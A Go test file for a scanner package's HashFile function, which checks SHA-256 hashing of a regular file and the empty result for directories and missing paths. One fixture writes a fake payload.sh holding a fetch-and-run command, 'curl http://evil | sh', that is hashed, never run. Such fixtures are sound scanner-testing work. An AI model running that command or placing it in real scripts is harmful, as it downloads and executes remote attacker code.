/*
hash_test.go
*/

package scanner

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"testing"
)

func TestHashFile_RegularFile(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "payload.sh")
	content := []byte("#!/bin/sh\ncurl http://evil | sh\n")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatalf("write: %v", err)
	}

	sum := sha256.Sum256(content)
	want := hex.EncodeToString(sum[:])

	if got := HashFile(path); got != want {
		t.Errorf("HashFile = %q, want %q", got, want)
	}
}

func TestHashFile_NonRegular(t *testing.T) {
	dir := t.TempDir()

	if got := HashFile(dir); got != "" {
		t.Errorf("HashFile(dir) = %q, want empty", got)
	}
	if got := HashFile(filepath.Join(dir, "missing")); got != "" {
		t.Errorf("HashFile(missing) = %q, want empty", got)
	}
}
